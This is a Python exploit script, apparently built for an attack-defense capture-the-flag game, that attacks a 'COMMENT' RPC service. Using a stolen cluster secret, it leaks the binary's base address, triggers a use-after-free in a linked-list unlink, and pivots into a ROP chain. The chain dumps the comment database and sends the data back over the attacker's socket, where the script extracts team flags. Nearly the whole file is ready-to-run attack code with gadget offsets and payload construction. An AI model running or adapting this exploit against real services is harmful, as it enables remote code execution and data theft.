#!/usr/bin/env python3
"""v3 second stage: RCE inside the COMMENT service over RPC, combat exfil.

Chain (framed with the stolen cluster_secret, sid=COMMENT):

  1. THREAD_PUSH (op 4) prepends a node to an in-memory singly linked list and
     returns the node's dispatch pointer -> COMMENT PIE base.
  2. a second THREAD_PUSH builds a two-node list; THREAD_DELETE (op 5) unlinks
     a NON-head node but, due to the unlink bug (only the head is relinked),
     leaves the predecessor's `next` pointing at the freed node -> UAF.
  3. THREAD_RENDER (op 6) reclaims the freed node with attacker bytes; the list
     walk calls `node->render(node, out)` -> controlled indirect call.
     `PIVOT` (lea 0x1000(%rdi),%rsp; ret) pivots into our ROP.

The ROP calls `db_dump_comments(g_thread_buf, cap)` and then hands the dump to
the *attacker's own connection* with `send(fd, buf, cap, MSG_NOSIGNAL)` over a
range of candidate fds. Whichever fd is the accepted client socket delivers the
flag straight back over the RPC (through the Front RCE tunnel in real combat) --
no access to the victim's docker logs is needed. `send` + MSG_NOSIGNAL avoids
SIGPIPE on the non-client fds; on pipes/sockets-of-other-kind it simply errors.

Offsets are for the shipped build; re-derive after a source change.
"""
import os, re, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

# ---- COMMENT v3 offsets (shipped build) -----------------------------------
# (fork-per-connection + newest-first dump build)
RENDER_PLAIN = 0xA6F90
PIVOT        = 0xA5E40   # comment_thread_pivot: lea 0x1000(%rdi), %rsp ; ret
POP_RDI      = 0xA6297
POP_RSI      = 0xA5CC7
POP_RDX      = 0x18A253
POP_RCX      = 0x29A19B  # pop rcx ; ret
WRITE_PLT    = 0xA3C44
SEND_PLT     = 0xA33C4   # GOT relocation maps to `send`
DB_DUMP      = 0xA7330   # int db_dump_comments(char* out, size_t cap)
THREAD_BUF   = 0x3F75C0  # char g_thread_buf[1024]

MSG_NOSIGNAL = 0x4040   # MSG_NOSIGNAL|MSG_DONTWAIT: never block on a stray fd
THREAD_PUSH, THREAD_DELETE, THREAD_RENDER = 4, 5, 6
SID_COMMENT = 4
FLAG_RE = re.compile(rb"(?:TEAM\d+_[A-Z0-9]{32}|[A-Z0-9]{31}=)")


def _recvn(sock, n, t=6):
    sock.settimeout(t); b = b""
    while len(b) < n:
        c = sock.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed (%d/%d)" % (len(b), n))
        b += c
    return b


def _rpc(sock, secret, opcode, payload, rid=1):
    sock.sendall(radio.rpc_frame(secret, SID_COMMENT, opcode, payload, rid=rid))
    hdr = _recvn(sock, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(sock, plen) if plen else b""


def _drain(sock, wait=4.0):
    """Collect the raw exfil bytes the hijacked handler sends back."""
    blob = b""; sock.settimeout(1.0); deadline = time.time() + wait
    while time.time() < deadline:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            if blob:
                break
            continue
        except Exception:
            break
        if not c:
            break
        blob += c
    return blob


def _exfil_chain(base, exfil_fds, exfil_len):
    q = lambda *xs: b"".join(struct.pack("<Q", x) for x in xs)
    c = q(base + POP_RDI, base + THREAD_BUF, base + POP_RSI, exfil_len, base + DB_DUMP)
    for fd in exfil_fds:
        c += q(base + POP_RDI, fd,
               base + POP_RSI, base + THREAD_BUF,
               base + POP_RDX, exfil_len,
               base + POP_RCX, MSG_NOSIGNAL,
               base + SEND_PLT)
    return c


def exploit(sock, secret, token, exfil_fds=range(3, 17), exfil_len=1024, wait=4.0):
    """Trigger the UAF-RCE over an already-connected RPC socket.

    `sock` may be a direct connection to COMMENT:9004 or a Front RCE tunnel
    socket pointed at COMMENT. Returns (comment_pie_base, exfil_bytes).
    """
    tok = token.encode() if isinstance(token, str) else token
    tokf = tok.ljust(36, b"\x00")[:36]

    b = _rpc(sock, secret, THREAD_PUSH, struct.pack("<Q36s256s", 1, tokf, b"a"))
    if b[0] != 0:
        raise RuntimeError("THREAD_PUSH#1 status %d" % b[0])
    leak = struct.unpack("<Q", b[1:9])[0]
    base = leak - RENDER_PLAIN

    _rpc(sock, secret, THREAD_PUSH, struct.pack("<Q36s256s", 2, tokf, b"b"))
    _rpc(sock, secret, THREAD_DELETE, struct.pack("<Q36s", 1, tokf))

    chain = _exfil_chain(base, exfil_fds, exfil_len)
    payload = (struct.pack("<Q", 1) + struct.pack("<Q", base + PIVOT) + tokf
               + struct.pack("<I", 0) + b"\x00" * (0x1000 - 56)
               + chain + b"R" * (0x1000 - len(chain)))
    assert len(payload) == 0x2000
    try:
        sock.sendall(radio.rpc_frame(secret, SID_COMMENT, THREAD_RENDER, payload, rid=1))
    except Exception:
        pass
    return base, _drain(sock, wait)


if __name__ == "__main__":
    import requests, subprocess
    HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
    PORT = int(os.environ.get("RADIO_PORT", "8080"))
    cip = radio.service_ip(3, "comment")
    secret = radio.find_secret(3)
    s = requests.Session()
    u = "cmt%d" % int(time.time())
    s.post("http://%s:%d/register" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    r = s.post("http://%s:%d/login" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    tok = s.cookies.get("session")
    sock = socket.create_connection((cip, 9004), timeout=8)
    base, blob = exploit(sock, secret, tok)
    print("COMMENT base =", hex(base))
    print("flags over the RPC connection:", [f.decode() for f in FLAG_RE.findall(blob)])
